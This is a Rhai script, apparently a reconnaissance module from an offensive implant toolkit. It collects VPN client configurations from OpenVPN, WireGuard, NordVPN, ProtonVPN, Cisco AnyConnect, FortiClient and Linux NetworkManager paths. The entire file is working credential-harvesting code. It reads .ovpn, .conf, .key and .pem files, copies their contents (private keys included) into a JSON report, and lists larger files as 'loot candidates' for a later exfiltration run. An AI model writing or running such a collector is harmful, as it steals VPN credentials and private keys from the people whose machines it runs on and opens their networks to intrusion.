// recon_vpn.rhai - VPN client configuration collector (vectra Mod*Vpn set).
//
// Covers OpenVPN, WireGuard, NordVPN, ProtonVPN, Windscribe, Cisco
// AnyConnect and FortiClient on Windows; /etc/openvpn, /etc/wireguard and
// NetworkManager VPN connections on Linux.
//
// .ovpn/.conf profiles frequently embed private keys, so small text configs
// (<= 32 KiB) are inlined into the report; larger/binary files are listed
// with path+size only (loot candidates for a hunter exfil run).
//
// Output: {"vpn": {"artifacts": [...], "count": n, "errors": [...]}}.

fn json_escape(s) {
    let out = "";
    for c in s {
        if c == '\\' { out += "\\\\"; }
        else if c == '"' { out += "\\\""; }
        else if c == '\n' { out += "\\n"; }
        else if c == '\r' { out += "\\r"; }
        else if c == '\t' { out += "\\t"; }
        else { out += c; }
    }
    out
}

let is_win = internal_env("OS") == "Windows_NT";
let sep = if is_win { "\\" } else { "/" };
let artifacts = "";
let count = 0;
let errors = "";
let inline_cap = 32 * 1024;

// Interesting config extensions for inline content.
fn wants_inline(name) {
    let ln = name.to_lower();
    ln.ends_with(".ovpn") || ln.ends_with(".conf") || ln.ends_with(".nmconnection")
        || ln.ends_with(".xml") || ln.ends_with(".json") || ln.ends_with(".txt")
        || ln.ends_with(".pbk") || ln.ends_with(".pem") || ln.ends_with(".key")
        || ln.ends_with(".crt") || ln.ends_with(".cfg")
}

// (client label, directory) pairs - scanned non-recursively below.
let dirs = [];
if is_win {
    let up = internal_env("USERPROFILE");
    let la = internal_env("LOCALAPPDATA");
    let pf = internal_env("ProgramFiles");
    let pd = internal_env("ProgramData");
    dirs = [
        ["openvpn",      up + "\\OpenVPN\\config"],
        ["openvpn",      pf + "\\OpenVPN\\config"],
        ["wireguard",    pf + "\\WireGuard\\Data\\Configurations"],
        ["nordvpn",      la + "\\NordVPN"],
        ["protonvpn",    la + "\\ProtonVPN"],
        ["windscribe",   la + "\\Windscribe"],
        ["anyconnect",   pd + "\\Cisco\\Cisco AnyConnect Secure Mobility Client\\Profile"],
        ["forticlient",  la + "\\FortiClient"],
        ["ras-phonebook", internal_env("APPDATA") + "\\Microsoft\\Network\\Connections\\Pbk"]
    ];
} else {
    let home = internal_env("HOME");
    dirs = [
        ["openvpn",   "/etc/openvpn"],
        ["openvpn",   "/etc/openvpn/client"],
        ["wireguard", "/etc/wireguard"],
        ["nm-vpn",    "/etc/NetworkManager/system-connections"],
        ["openvpn",   home + "/.openvpn"],
        ["protonvpn", home + "/.config/Proton/VPN"]
    ];
}

for d in dirs {
    let client = d[0];
    let dir = d[1];
    let listing = internal_ls(dir);
    if internal_json_get(listing, "error") != "null" { continue; }
    let i = 0;
    loop {
        let name = internal_json_get(listing, i.to_string() + ".name");
        if name == "null" { break; }
        let is_dir = internal_json_get(listing, i.to_string() + ".is_dir") == "true";
        let size = parse_int(internal_json_get(listing, i.to_string() + ".size"));
        i += 1;
        if is_dir { continue; }
        let ln = name.to_lower();
        // Only config-shaped files - skip logs, caches, binaries.
        if !wants_inline(name) { continue; }
        let full = dir + sep + name;
        let content = "";
        if size > 0 && size <= inline_cap {
            let body = internal_read(full);
            if !body.starts_with("Error") && body.len() > 0 { content = body; }
        }
        if artifacts.len() > 0 { artifacts += ","; }
        artifacts += "{\"client\":\"" + json_escape(client) + "\""
            + ",\"path\":\"" + json_escape(full) + "\""
            + ",\"size\":" + size
            + ",\"inlined\":" + (if content.len() > 0 { "true" } else { "false" })
            + ",\"content\":\"" + json_escape(content) + "\"}";
        count += 1;
    }
}

if count == 0 {
    errors = "\"no vpn client configs found\"";
}

return "{\"vpn\":{\"count\":" + count
    + ",\"artifacts\":[" + artifacts + "]"
    + ",\"errors\":[" + errors + "]}}";
